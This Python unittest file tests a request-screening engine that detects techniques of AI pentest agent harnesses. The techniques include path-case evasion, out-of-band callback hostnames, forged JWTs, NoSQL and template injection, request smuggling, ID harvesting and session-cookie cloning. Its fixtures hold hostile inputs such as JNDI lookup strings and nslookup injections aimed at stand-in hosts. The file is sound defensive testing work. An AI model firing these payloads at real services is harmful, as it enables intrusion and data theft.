"""Techniques an AI pentest agent harness uses, as the server sees them.

Modeled on an open-source autonomous pentest harness read in December 2026: path-case variants to dodge rate
limits, interactsh-style callback hostnames, tampered JWTs, NoSQL operators, object-ID harvesting, mass
assignment, and request-smuggling probes.
"""
import base64
import json
import time
import unittest

from oluso.engine import Engine, object_id
from oluso.policy import PolicyError, load_policy
from oluso.request import canonical_path
from oluso.signals import request_signals
from tests.helpers import CHROME_159, chrome_headers, req, rulepack

CHROME_158 = CHROME_159.replace("159.0.0.0", "158.0.0.0")

RP = rulepack()

POLICY = {
    "version": "agent-test-1",
    "mode": "enforce",
    "routes": [
        {"name": "login", "hosts": ["pay.example.com"], "path_prefix": "/api/auth/login", "methods": ["POST"],
         "action": "login"},
        {"name": "orders", "path_prefix": "/api/orders/", "action": "orders"},
        {"name": "sign-up", "path_prefix": "/api/auth/register", "methods": ["POST"], "action": "signup"},
    ],
    "actions": {
        "default": {"challenge_at": 60, "block_at": 100},
        "login": {"limits": [{"name": "ip-failures", "by": "ip", "outcome": "failure", "max": 5, "window": 900,
                              "verdict": "challenge"}]},
        "orders": {"limits": [
            {"name": "object-harvest", "by": "ip_objects", "max": 20, "window": 600, "verdict": "block",
             "flag_ttl": 3600},
            {"name": "object-probe", "by": "fingerprint_objects", "outcome": "not_found", "max": 10,
             "window": 600, "verdict": "challenge"},
        ]},
        "signup": {"forbidden_fields": ["is_admin", "role", "is_staff"]},
    },
}


class Clock:
    def __init__(self, now=1_800_000_000.0):
        self.now = now

    def __call__(self):
        return self.now


def keys(request, **kwargs):
    return {s.key for s in request_signals(request, RP, **kwargs)}


def jwt(header: dict, payload: dict, signature: str = "") -> str:
    def part(obj):
        return base64.urlsafe_b64encode(json.dumps(obj).encode()).rstrip(b"=").decode()
    return f"{part(header)}.{part(payload)}.{signature}"


LOGIN = dict(method="POST", host="pay.example.com")


class EngineTestCase(unittest.TestCase):
    def setUp(self):
        self.clock = Clock()
        self.engine = Engine(load_policy(POLICY), rulepack(), clock=self.clock)

    def decide(self, request, **kwargs):
        return self.engine.decide(request, **kwargs)


class PathVariantTests(EngineTestCase):
    def test_canonical_path(self):
        cases = {
            "/API/Auth/Login": "/api/auth/login",
            "/api/auth/login/": "/api/auth/login",
            "//api//auth/login": "/api/auth/login",
            "/api/./auth/x/../login": "/api/auth/login",
            "/api/auth/%6Cogin": "/api/auth/login",
            "/api/auth/login;jsessionid=1": "/api/auth/login",
            "/api\\auth\\login": "/api/auth/login",
            "/": "/",
            "": "/",
        }
        for raw, expected in cases.items():
            with self.subTest(raw=raw):
                self.assertEqual(canonical_path(raw), expected)

    def test_spellings_of_a_protected_path_reach_its_route(self):
        for path in ("/API/auth/login", "/Api/Auth/Login/", "//api/auth/login", "/api/./auth/login",
                     "/api/auth/%6cogin", "/api/auth/login;x=1", "/api\\auth\\login"):
            with self.subTest(path=path):
                self.assertEqual(self.decide(req(path, **LOGIN)).route, "login")

    def test_a_variant_spelling_is_a_signal(self):
        decision = self.decide(req("/API/auth/login", **LOGIN))
        self.assertIn("path_variant", {s.key for s in decision.signals})

    def test_the_exact_path_and_a_trailing_slash_are_not_variants(self):
        for path in ("/api/auth/login", "/api/auth/login/"):
            with self.subTest(path=path):
                decision = self.decide(req(path, **LOGIN))
                self.assertEqual((decision.route, decision.signals), ("login", []))

    def test_case_variants_share_one_rate_limit(self):
        variants = ["/api/auth/login", "/API/auth/login", "/Api/auth/login", "/api/AUTH/login",
                    "/api/auth/LOGIN"]
        for path in variants:
            request = req(path, ip="203.0.113.7", **LOGIN)
            self.engine.record_outcome(request, self.decide(request), 401)
        decision = self.decide(req("/api/Auth/Login", ip="203.0.113.7", **LOGIN))
        self.assertIn("ip-failures", decision.limits)
        self.assertNotEqual(decision.verdict, "allow")


LABEL = "d4r1tkqe0h7v2m9c3b5a" + "ybndrfg8ejkmc"  # 20 base32hex characters, then 13 z-base-32 characters
HASHED = "v3b9d1c7e5a4f8b6d2c1e9a7b4c6d8e1f"  # a v and an MD5 hash, as some build tools name files


class CallbackShapeTests(unittest.TestCase):
    def test_an_interactsh_style_hostname_on_any_domain(self):
        for body in (json.dumps({"avatar_url": f"https://{LABEL}.callbacks.example.net/p.png"}),
                     f"bio=![x](https://{LABEL}.anything.example/p)",
                     f"url=http://sub.{LABEL}.example.org"):
            with self.subTest(body=body):
                self.assertIn("oob_callback_shape", keys(req("/api/profile", method="POST", body=body)))

    def test_in_the_query_string(self):
        self.assertIn("oob_callback_shape", keys(req("/api/preview", query=f"url=https%3A%2F%2F{LABEL}.x.example")))

    def test_ordinary_long_hostnames_and_hashes_are_not_callbacks(self):
        bodies = [
            # Function URL ids are 32 characters.
            json.dumps({"webhook": "https://abcdefghij0123456789abcdefghij01.lambda-url.us-east-1.on.aws/"}),
            # A 40-character commit hash is not a hostname label.
            json.dumps({"commit": "9f2c4e6a8b0d1f3e5a7c9b1d3f5e7a9c1b3d5f7e"}),
            # 33 characters, but "l" and "0" are not z-base-32, so the nonce can't be.
            json.dumps({"url": "https://d4r1tkqe0h7v2m9c3b5al0ndrfg8ejkmc.example.net"}),
            json.dumps({"site": "https://www.example.com/a/very/long/path/that/is/fine"}),
        ]
        for body in bodies:
            with self.subTest(body=body):
                self.assertNotIn("oob_callback_shape", keys(req("/api/profile", method="POST", body=body)))

    def test_hashed_file_names_are_not_callbacks(self):
        for name in ("functions.js", "global-head.min.js", "nav_menu.js", "main.css.map", "min", "bundle", "scss",
                     "webmanifest", "heic", "vue", "js.br", "lib@2.js", "js.LICENSE", "mkv", "tar.gz", "yml", "dat",
                     "3", "a.12"):
            with self.subTest(name=name):
                self.assertEqual(keys(req(f"/static/{HASHED}.{name}")), set())
                beacon = json.dumps({"slowest": f"https://static.example.com/js/{HASHED}.{name}?v=2"})
                self.assertEqual(keys(req("/rum", method="POST", body=beacon)), set())
                self.assertEqual(keys(req("/f.woff2", headers=chrome_headers(
                    Referer=f"https://app.example.com/{HASHED}.{name}"))), set())
        for label in (HASHED[1:] + "s", HASHED[1:] + "4"):  # a thumbnail's size after the hash
            with self.subTest(label=label):
                self.assertEqual(keys(req(f"/thumbs/{label}.jpg")), set())

    def test_a_file_name_after_the_hostname_hides_nothing(self):
        for query in (f"url=https%3A%2F%2F{LABEL}.example.net%2Fmain.js", f"host={LABEL}.example.net%00.png",
                      f"host={LABEL}.example.net%3F.css", f"host={LABEL}.example.net%23.js",
                      f"host={LABEL}.example.net:80",
                      f"host={LABEL}.example.zip", f"host={LABEL}.example.mov", f"host={LABEL}.js.example.net",
                      f"host={LABEL}.example.net.", f"host=a;nslookup+{LABEL}.example.net"):
            with self.subTest(query=query):
                self.assertIn("oob_callback_shape", keys(req("/preview", query=query)))
        for path in (f"/proxy/{LABEL}.example.net/logo.png", f"/$%7Bjndi:ldap:%2F%2F{LABEL}.example.net%2Fa%7D"):
            with self.subTest(path=path):
                self.assertIn("oob_callback_shape", keys(req(path)))
        # An app that serves /favicon/<host>.png drops the extension and fetches the host, on any domain.
        for domain in ("com", "net", "io", "dev", "xyz", "co.uk"):
            for extension in ("png", "ico", "js", "json", "php"):
                with self.subTest(domain=domain, extension=extension):
                    self.assertIn("oob_callback_shape", keys(req(f"/favicon/{LABEL}.example.{domain}.{extension}")))
                    self.assertIn("oob_callback_shape", keys(req("/thumb", query=(
                        f"src=http%3A%2F%2F{LABEL}.example.{domain}.{extension}"))))

    def test_in_a_header(self):
        for name, value in (("Referer", f"http://{LABEL}.example.net/ref"),
                            ("X-Forwarded-Host", f"{LABEL}.example.net"),
                            ("X-Api-Version", "${jndi:ldap://" + LABEL + ".example.net/a}"),
                            ("From", f"root@{LABEL}\u3002example.net"),
                            ("From", f"root@{LABEL[:9]}\u00ad{LABEL[9:]}.example.net"),
                            ("Referer", f"https://app.example.com/?u=http%3A%2F%2F{LABEL}.example.net%2F"),
                            ("Referer", f"https://app.example.com/?u=http%253A%252F%252F{LABEL}.example.net%252F"),
                            ("Referer", f"https://{LABEL}%2Eexample.net/")):
            with self.subTest(name=name, value=value):
                self.assertIn("oob_callback_shape", keys(req("/", headers=chrome_headers(**{name: value}))))

    def test_in_a_cookie(self):
        for value in (f"http://{LABEL}.example.net/", f"http%3A%2F%2F{LABEL}.example.net%2F",
                      f"http%253A%252F%252F{LABEL}.example.net", f"`nslookup {LABEL}.example.net`",
                      f"nslookup+{LABEL}.example.net", f"a%40{LABEL}\u3002example.net"):
            with self.subTest(value=value):
                self.assertIn("oob_callback_shape", keys(req("/", headers=chrome_headers(Cookie=f"a=1; next={value}"))))
        # A signed cookie is a random token, a dot, and a signature, which can have the shape by chance.
        for value in (f"{LABEL}.c2lnbmF0dXJl", f"s%3A{LABEL}.c2lnbmF0dXJl", f"1|{LABEL}.c2ln", f"//{HASHED}.c2ln"):
            with self.subTest(value=value):
                self.assertEqual(keys(req("/", headers=chrome_headers(Cookie=f"a=1; sid={value}"))), set())

    def test_many_labels_are_read_in_linear_time(self):
        started = time.perf_counter()
        for body in ((LABEL + ".") * 1800 + "js", LABEL + ".a" * 30000 + ".js", LABEL + "." + "a" * 60000 + ".js!"):
            keys(req("/api/profile", method="POST", body=body))
            keys(req("/", headers=chrome_headers(Referer="%2525" + body, Cookie="a=//" + body)))
        self.assertLess(time.perf_counter() - started, 3.0)


class TokenTests(EngineTestCase):
    def test_alg_none_in_the_authorization_header(self):
        for alg in ("none", "None", "NONE", "nOnE"):
            with self.subTest(alg=alg):
                token = jwt({"alg": alg, "typ": "JWT"}, {"sub": "1", "role": "admin"})
                request = req("/api/me", headers=chrome_headers(Authorization=f"Bearer {token}"))
                self.assertIn("jwt_tampered", keys(request))

    def test_alg_none_in_a_cookie_or_query(self):
        token = jwt({"alg": "none"}, {"sub": "1"})
        self.assertIn("jwt_tampered", keys(req("/api/me", headers=chrome_headers(Cookie=f"session={token}; a=b"))))
        self.assertIn("jwt_tampered", keys(req("/api/me", query=f"token={token}")))

    def test_key_id_path_traversal(self):
        token = jwt({"alg": "HS256", "kid": "../../../../dev/null"}, {"sub": "1"}, "c2ln")
        self.assertIn("jwt_tampered", keys(req("/api/me", headers=chrome_headers(Authorization=f"Bearer {token}"))))

    def test_a_tampered_token_blocks(self):
        token = jwt({"alg": "none"}, {"sub": "1"})
        decision = self.decide(req("/api/me", headers=chrome_headers(Authorization=f"Bearer {token}")))
        self.assertEqual(decision.verdict, "block")

    def test_a_header_nested_past_512_levels(self):
        # some parsers refuse a header this deep and others read it, so it could hide alg none from one of them
        for alg in ("none", "HS256"):
            with self.subTest(alg=alg):
                header = f'{{"alg":"{alg}","x":' + "[" * 600 + "]" * 600 + "}"
                head = base64.urlsafe_b64encode(header.encode()).rstrip(b"=").decode()
                request = req("/api/me", headers=chrome_headers(Authorization=f"Bearer {head}.e30.c2ln"))
                self.assertIn("jwt_tampered", keys(request))

    def test_ordinary_signed_tokens_and_junk_raise_nothing(self):
        good = jwt({"alg": "RS256", "typ": "JWT", "kid": "2026-key-1"}, {"sub": "1"}, "c2lnbmF0dXJl")
        for value in (f"Bearer {good}", "Bearer eyJ!!!.not.base64", "Bearer eyJhbGciOiJ", "Basic dXNlcjpwYXNz"):
            with self.subTest(value=value):
                self.assertEqual(keys(req("/api/me", headers=chrome_headers(Authorization=value))), set())


class NoSqlTests(unittest.TestCase):
    def test_operators_in_a_login_form_or_json(self):
        form = req("/api/auth/login", method="POST", body="username=admin&password%5B%24ne%5D=x",
                   headers=chrome_headers(**{"Content-Type": "application/x-www-form-urlencoded"}))
        self.assertIn("injection_probe", keys(form))
        body = json.dumps({"username": "admin", "password": {"$ne": None}})
        self.assertIn("injection_probe", keys(req("/api/auth/login", method="POST", body=body)))
        body = json.dumps({"filter": {"$where": "sleep(100)"}})
        self.assertIn("injection_probe", keys(req("/api/search", method="POST", body=body)))

    def test_dollar_amounts_are_not_operators(self):
        body = json.dumps({"note": "costs $5, not $ne", "currency": "$"})
        self.assertNotIn("injection_probe", keys(req("/api/orders", method="POST", body=body)))


class ObjectHarvestTests(EngineTestCase):
    def test_object_ids(self):
        self.assertEqual(object_id(req("/api/orders/123/items")), "123")
        self.assertEqual(object_id(req("/api/orgs/5/users/17")), "5/17")
        self.assertEqual(object_id(req("/api/users/0b7c6a9e-2f7d-4b0c-9c1e-6f7a5b4c3d2e")),
                         "0b7c6a9e-2f7d-4b0c-9c1e-6f7a5b4c3d2e")
        self.assertEqual(object_id(req("/api/orders/", query="id=55&page=2")), "55")
        self.assertEqual(object_id(req("/api/orders/", query="order_id=9")), "9")
        self.assertIsNone(object_id(req("/api/orders/")))
        self.assertIsNone(object_id(req("/api/orders/", query="page=2&limit=50")))
        self.assertEqual(object_id(req("/api/customers/cus_N8f2kLm9q")), "cus_n8f2klm9q")
        self.assertIsNone(object_id(req("/api/auth_callback/")))

    def test_walking_through_ids_is_blocked(self):
        verdicts = [self.decide(req(f"/api/orders/{n}", ip="203.0.113.9")).verdict for n in range(1, 22)]
        self.assertEqual(verdicts[:20], ["allow"] * 20)
        self.assertEqual(verdicts[20], "block")
        later = self.decide(req("/api/orders/1", ip="203.0.113.9"))
        self.assertEqual(later.verdict, "block")  # the address stays flagged

    def test_reopening_the_same_orders_is_fine(self):
        for _ in range(40):
            for n in (1, 2, 3):
                self.assertEqual(self.decide(req(f"/api/orders/{n}", ip="37.89.10.20")).verdict, "allow")

    def test_many_ids_that_are_not_found(self):
        headers = chrome_headers()
        for n in range(100, 110):
            request = req(f"/api/orders/{n}", ip=f"198.51.100.{n - 99}", headers=headers)
            self.engine.record_outcome(request, self.decide(request), 404)
        decision = self.decide(req("/api/orders/500", ip="198.51.100.50", headers=headers))
        self.assertIn("object-probe", decision.limits)
        self.assertEqual(decision.verdict, "challenge")

    def test_one_missing_order_opened_from_many_addresses(self):
        headers = chrome_headers()
        for n in range(1, 16):
            request = req("/api/orders/404", ip=f"198.51.100.{n}", headers=headers)
            self.engine.record_outcome(request, self.decide(request), 404)
        decision = self.decide(req("/api/orders/404", ip="198.51.100.99", headers=headers))
        self.assertEqual((decision.limits, decision.verdict), ([], "allow"))

    def test_policy_accepts_object_limits(self):
        policy = load_policy(POLICY)
        self.assertEqual([lim.by for lim in policy.action("orders").limits], ["ip_objects", "fingerprint_objects"])


class ForbiddenFieldTests(EngineTestCase):
    def signup(self, body, content_type="application/json"):
        return self.decide(req("/api/auth/register", method="POST", body=body,
                               headers=chrome_headers(**{"Content-Type": content_type})))

    def test_a_privilege_field_on_sign_up_blocks(self):
        decision = self.signup(json.dumps({"email": "ada@example.com", "password": "x", "is_admin": True}))
        self.assertIn("forbidden_field", {s.key for s in decision.signals})
        self.assertEqual(decision.verdict, "block")

    def test_nested_and_form_fields(self):
        self.assertEqual(self.signup(json.dumps({"user": {"email": "a@example.com", "Role": "admin"}})).verdict,
                         "block")
        self.assertEqual(self.signup("email=a%40example.com&user%5Bis_staff%5D=1",
                                     "application/x-www-form-urlencoded").verdict, "block")

    def test_ordinary_sign_up_passes(self):
        decision = self.signup(json.dumps({"email": "ada@example.com", "password": "x", "full_name": "Ada"}))
        self.assertEqual(decision.verdict, "allow")

    def test_other_actions_do_not_check_these_fields(self):
        body = json.dumps({"role": "buyer"})
        decision = self.decide(req("/api/orders/1", method="POST", body=body,
                                   headers=chrome_headers(**{"Content-Type": "application/json"})))
        self.assertNotIn("forbidden_field", {s.key for s in decision.signals})

    def test_forbidden_fields_must_be_a_list_of_names(self):
        bad = json.loads(json.dumps(POLICY))
        bad["actions"]["signup"]["forbidden_fields"] = "is_admin"
        with self.assertRaises(PolicyError):
            load_policy(bad)


class DesyncTests(unittest.TestCase):
    def test_both_framing_headers(self):
        headers = chrome_headers(**{"Content-Length": "4", "Transfer-Encoding": "chunked"})
        self.assertIn("desync_probe", keys(req("/", method="POST", headers=headers)))

    def test_obfuscated_header_name(self):
        headers = chrome_headers(**{"Transfer-Encoding\t": "chunked"})
        self.assertIn("desync_probe", keys(req("/", method="POST", headers=headers)))

    def test_plain_chunked_upload_is_fine(self):
        headers = {"User-Agent": "okhttp/4.12.0", "Transfer-Encoding": "chunked"}
        self.assertNotIn("desync_probe", keys(req("/upload", method="POST", headers=headers)))


class CairnTests(unittest.TestCase):
    """Traces of an agent framework that drives stock tools from one container: several tools from one address,
    callbacks to its own public IP, and payload families the first pass missed."""

    def test_ffuf_default_user_agent(self):
        self.assertIn("ua_attack_tool", keys(req(headers={"User-Agent": "Fuzz Faster U Fool v2.1.0-dev"})))

    def test_desktop_chrome_with_a_full_build_number(self):
        ua = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
              "Chrome/142.0.6280.45 Safari/537.36")
        self.assertIn("ua_impossible_version", keys(req(headers=chrome_headers(ua))))

    def test_real_chrome_builds_and_embedders_are_fine(self):
        uas = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 "
            "Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 "
            "Safari/537.36 Edg/159.0.3405.86",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/158.0.7339.80 Electron/40.1.0 Safari/537.36",
            "Mozilla/5.0 (Linux; Android 14; SM-A146P Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like "
            "Gecko) Version/4.0 Chrome/158.0.7339.207 Mobile Safari/537.36",
        ]
        for ua in uas:
            with self.subTest(ua=ua):
                self.assertNotIn("ua_impossible_version", keys(req(headers=chrome_headers(ua))))

    def test_a_callback_to_the_senders_own_address(self):
        body = json.dumps({"webhook_url": "http://37.89.10.20:8000/cb"})
        found = keys(req("/api/hooks", method="POST", body=body, ip="37.89.10.20"))
        self.assertIn("callback_to_sender", found)
        other = keys(req("/api/hooks", method="POST", body=body, ip="62.58.3.4"))
        self.assertNotIn("callback_to_sender", other)

    def test_serialized_objects(self):
        self.assertIn("deserialization_probe", keys(req("/api/session", query="data=rO0ABXNyABFqYXZhLnV0aWwu")))
        body = "state=" + "O%3A8%3A%22stdClass%22%3A0%3A%7B%7D"
        self.assertIn("deserialization_probe", keys(req("/api/cart", method="POST", body=body)))
        self.assertNotIn("deserialization_probe", keys(req("/api/cart", query="note=rock+on")))
        self.assertNotIn("deserialization_probe", keys(req("/api/parts", query="name=Gasvalve+3")))

    def test_prototype_pollution(self):
        body = json.dumps({"name": "x", "__proto__": {"isAdmin": True}})
        self.assertIn("prototype_pollution", keys(req("/api/profile", method="POST", body=body)))
        self.assertIn("prototype_pollution",
                      keys(req("/api/profile", method="POST", body="constructor%5Bprototype%5D%5BisAdmin%5D=1")))
        self.assertNotIn("prototype_pollution",
                         keys(req("/api/profile", method="POST", body=json.dumps({"constructor": "Ada Builders"}))))

    def test_writes_to_files_that_run_code(self):
        for path in ("/api/files/sitecustomize.py", "/api/upload/.ssh/authorized_keys"):
            with self.subTest(path=path):
                self.assertIn("injection_probe", keys(req(path, method="PUT", body="x")))

    def test_bare_service_names_are_internal(self):
        for url in ("http://redis:6379/", "http://qdrant:6333/collections", "http://metadata/computeMetadata/v1/"):
            with self.subTest(url=url):
                self.assertIn("internal_url", keys(req("/api/import", method="POST",
                                                       body=json.dumps({"url": url}))))
        self.assertNotIn("internal_url",
                         keys(req("/api/import", method="POST", body=json.dumps({"url": "https://example.com/a"}))))

    def test_a_website_typed_without_its_domain_is_not_blocked(self):
        found = keys(req("/api/profile", method="POST", body=json.dumps({"website": "http://mysite"})))
        self.assertNotIn("internal_url", found)
        self.assertIn("single_label_url", found)

    def test_more_token_header_tricks(self):
        for header in ({"alg": "RS256", "jku": "https://keys.example.net/jwks.json"},
                       {"alg": "RS256", "x5u": "https://keys.example.net/cert.pem"},
                       {"alg": "RS256", "jwk": {"kty": "RSA", "n": "abc", "e": "AQAB"}}):
            with self.subTest(header=header):
                token = jwt(header, {"sub": "1"}, "c2ln")
                self.assertIn("jwt_tampered", keys(req("/api/me",
                                                       headers=chrome_headers(Authorization=f"Bearer {token}"))))
        stripped = jwt({"alg": "HS256", "typ": "JWT"}, {"sub": "1", "role": "admin"}, "")
        self.assertIn("jwt_tampered", keys(req("/api/me", headers=chrome_headers(Authorization=f"Bearer {stripped}"))))


class ToolsFromOneAddressTests(unittest.TestCase):
    POLICY = {
        "version": "tools-1", "mode": "enforce",
        "actions": {"default": {"challenge_at": 60, "block_at": 100, "limits": [
            {"name": "many-clients", "by": "ip_fingerprints", "max": 3, "window": 3600, "verdict": "block",
             "flag_ttl": 86400}]}},
    }

    def setUp(self):
        self.engine = Engine(load_policy(self.POLICY), rulepack(), clock=lambda: 1_800_000_000.0)

    def test_several_tools_from_one_address(self):
        uas = ["curl/8.5.0", "Fuzz Faster U Fool v2.1.0-dev", "python-requests/2.32.3", "Go-http-client/1.1"]
        verdicts = [self.engine.decide(req("/", ip="37.89.10.21", headers={"User-Agent": ua})).limits
                    for ua in uas]
        self.assertEqual(verdicts[:3], [[], [], []])
        self.assertEqual(verdicts[3], ["many-clients"])

    def test_one_browser_many_times(self):
        for _ in range(50):
            decision = self.engine.decide(req("/", ip="37.89.10.22"))
            self.assertEqual(decision.limits, [])


class OtherHarnessTests(unittest.TestCase):
    """Traces from PentAGI, HexStrike AI, and CAI: self-named clients, a real browser behind a fake user agent, a
    malformed Chrome version, sqlmap's random old user agents, and URLs aimed at raw public addresses."""

    def test_hexstrike_names_itself(self):
        for ua in ("HexStrike-HTTP-Framework/1.0 (Advanced Security Testing)",
                   "HexStrike-BrowserAgent/1.0 (Security Testing)"):
            with self.subTest(ua=ua):
                self.assertIn("ua_attack_tool", keys(req(headers={"User-Agent": ua})))
        self.assertIn("injection_probe", keys(req("/search", query="q=%3ChexstrikeXSSTest123%3E")))
        self.assertNotIn("injection_probe", keys(req("/search", query="q=hexstrike+ai+review")))

    def test_template_probes_in_other_syntaxes(self):
        for query in ("name=%24%7B7*7%7D", "name=%23%7B7*7%7D"):
            with self.subTest(query=query):
                self.assertIn("injection_probe", keys(req("/profile", query=query)))

    def test_browser_headers_under_a_tool_user_agent(self):
        headers = chrome_headers()
        headers["User-Agent"] = "SomeAgent/1.0 (Security Testing)"
        self.assertIn("ua_header_mismatch", keys(req(headers=headers)))
        # Node's built-in fetch sends Sec-Fetch-Mode, and only that one, under its own user agent.
        node = {"User-Agent": "node", "Accept": "*/*", "Accept-Language": "*", "Sec-Fetch-Mode": "cors",
                "Accept-Encoding": "gzip, deflate"}
        for plain in (node, {"User-Agent": "okhttp/4.12.0", "Accept-Encoding": "gzip"}, {"User-Agent": "curl/8.5.0"},
                      chrome_headers()):
            with self.subTest(headers=plain):
                self.assertNotIn("ua_header_mismatch", keys(req(headers=plain)))

    def test_chrome_version_with_two_parts(self):
        ua = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 "
              "Safari/537.36")
        self.assertIn("ua_impossible_version", keys(req(headers=chrome_headers(ua))))
        real = (("Mozilla/5.0 (iPhone; CPU iPhone OS 18_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) "
                 "CriOS/158.0.7339.122 Mobile/15E148 Safari/604.1"),
                ("Mozilla/5.0 (Linux; Android 14; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Mobile "
                 "Safari/537.36"),
                ("Mozilla/5.0 (Linux; Android 10; K; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 "
                 "Chrome/158.0.7339.122 Mobile Safari/537.36"),
                ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
                 "HeadlessChrome/158.0.7339.122 Safari/537.36"))
        for ua in real:
            with self.subTest(ua=ua):
                self.assertNotIn("ua_impossible_version", keys(req(headers={"User-Agent": ua})))

    def test_retired_browsers_from_random_user_agent_lists(self):
        for ua in ("Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Trident/5.0)",
                   "Mozilla/5.0 (Windows NT 6.1; Trident/7.0; rv:11.0) like Gecko",
                   "Opera/9.80 (Windows NT 6.1; U; en) Presto/2.10.289 Version/12.00"):
            with self.subTest(ua=ua):
                self.assertIn("ua_stale_browser", keys(req(headers={"User-Agent": ua})))
        current = (("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/158.0.0.0 Safari/537.36 OPR/112.0.0.0"),
                   # Opera Mini still runs on feature phones and sends a Presto-era user agent.
                   ("Opera/9.80 (J2ME/MIDP; Opera Mini/9.80 (S60; SymbOS; Opera Mobi/23.348; U; en) Presto/2.5.25 "
                    "Version/10.54"))
        for ua in current:
            with self.subTest(ua=ua):
                self.assertNotIn("ua_stale_browser", keys(req(headers=chrome_headers(ua))))

    def test_url_to_a_raw_public_address(self):
        body = json.dumps({"callback": "http://1.1.1.1:28001/x"})
        found = keys(req("/api/hooks", method="POST", body=body, ip="62.58.3.4"))
        self.assertIn("ip_literal_url", found)
        self.assertNotIn("callback_to_sender", found)
        own = keys(req("/api/hooks", method="POST", body=body, ip="1.1.1.1"))
        self.assertIn("callback_to_sender", own)
        self.assertNotIn("ip_literal_url", own)
        named = keys(req("/api/hooks", method="POST", body=json.dumps({"callback": "https://hooks.example.com/x"})))
        self.assertNotIn("ip_literal_url", named)


class SessionCloneTests(unittest.TestCase):
    """A campaign signs in with a real headless browser, then copies the session cookie into scripts."""

    POLICY = {
        "version": "session-1", "mode": "enforce", "session_keys": ["sessionid", "authorization"],
        "actions": {"default": {"challenge_at": 60, "block_at": 100, "limits": [
            {"name": "session-clone", "by": "session_clients", "max": 1, "window": 3600, "verdict": "block",
             "flag_ttl": 3600}]}},
    }

    def setUp(self):
        self.engine = Engine(load_policy(self.POLICY), rulepack(), clock=lambda: 1_800_000_000.0)

    def test_a_cookie_copied_into_a_script(self):
        browser = chrome_headers(Cookie="theme=dark; sessionid=abc123")
        for _ in range(5):
            self.assertEqual(self.engine.decide(req("/account", headers=browser)).verdict, "allow")
        script = {"User-Agent": "python-requests/2.32.3", "Cookie": "sessionid=abc123"}
        decision = self.engine.decide(req("/api/transfers", headers=script))
        self.assertEqual(decision.verdict, "block")
        self.assertEqual(decision.limits, ["session-clone"])

    def test_the_copied_session_stays_blocked(self):
        now = [1_800_000_000.0]
        policy = json.loads(json.dumps(self.POLICY))
        policy["actions"]["default"]["limits"][0]["window"] = 600
        self.engine = Engine(load_policy(policy), rulepack(), clock=lambda: now[0])
        browser = chrome_headers(Cookie="sessionid=abc123")
        self.engine.decide(req("/account", headers=browser))
        self.engine.decide(req("/api/x", headers={"User-Agent": "python-requests/2.32.3",
                                                  "Cookie": "sessionid=abc123"}))
        now[0] += 700  # the limit's window has passed; the flag on the session hasn't
        self.assertEqual(self.engine.decide(req("/account", headers=browser)).verdict, "block")
        fresh = chrome_headers(Cookie="sessionid=new456")
        self.assertEqual(self.engine.decide(req("/account", headers=fresh)).verdict, "allow")

    def test_a_bearer_token_used_by_a_second_client(self):
        self.engine.decide(req("/api/me", headers=chrome_headers(Authorization="Bearer tok_1")))
        other = {"User-Agent": "Go-http-client/1.1", "Authorization": "Bearer tok_1"}
        self.assertEqual(self.engine.decide(req("/api/me", headers=other)).verdict, "block")

    def test_one_browser_sends_different_headers_on_pages_and_api_calls(self):
        page = chrome_headers(Cookie="sessionid=s1", Accept="text/html,application/xhtml+xml",
                              **{"Upgrade-Insecure-Requests": "1", "Sec-Fetch-Mode": "navigate",
                                 "Sec-Fetch-User": "?1"})
        api = chrome_headers(Cookie="sessionid=s1", **{"X-CSRFToken": "t", "Accept-Language": "fr",
                                                       "Content-Type": "application/json"})
        for headers in (page, api, page):
            self.assertEqual(self.engine.decide(req("/account", headers=headers)).limits, [])

    def test_a_browser_update_mid_session(self):
        # Chrome's update changes the version numbers, the order of its brands, and its decoy brand.
        before = chrome_headers(CHROME_158, Cookie="sessionid=s1")
        after = chrome_headers(CHROME_159, Cookie="sessionid=s1")
        after["Sec-Ch-Ua"] = '"Google Chrome";v="159", "Not(A:Brand";v="8", "Chromium";v="159"'
        for headers in (before, after):
            self.assertEqual(self.engine.decide(req("/account", headers=headers)).limits, [])
        script = {"User-Agent": CHROME_159, "Cookie": "sessionid=s1"}  # copied user agent, no client hints
        self.assertEqual(self.engine.decide(req("/account", headers=script)).limits, ["session-clone"])

    def test_separate_sessions_are_separate(self):
        self.engine.decide(req("/account", headers=chrome_headers(Cookie="sessionid=s1")))
        script = {"User-Agent": "python-requests/2.32.3", "Cookie": "sessionid=s2"}
        self.assertEqual(self.engine.decide(req("/account", headers=script)).limits, [])

    def test_a_key_that_ends_in_a_star_covers_a_cookie_named_for_each_site(self):
        self.engine = Engine(load_policy({**self.POLICY, "session_keys": ["wordpress_logged_in_*"]}), rulepack(),
                             clock=lambda: 1_800_000_000.0)
        browser = chrome_headers(Cookie="theme=dark; wordpress_logged_in_0a1b=ada")
        script = {"User-Agent": "python-requests/2.32.3"}
        self.assertEqual(self.engine.decide(req("/account", headers=browser)).limits, [])
        for cookie in ("wordpress_test_cookie=ada", "wordpress_logged_in=ada", "x_wordpress_logged_in_0a1b=ada",
                       "wordpress_logged_in_0a1b=grace"):
            with self.subTest(cookie=cookie):
                self.assertEqual(self.engine.decide(req("/account", headers={**script, "Cookie": cookie})).limits, [])
        # A header isn't a cookie, and junk copies of the cookie don't hide the real one.
        self.assertEqual(self.engine.decide(req("/account", headers={
            **script, "wordpress_logged_in_0a1b": "ada"})).limits, [])
        junk = "; ".join(f"wordpress_logged_in_0a1b=junk{i}" for i in range(12))
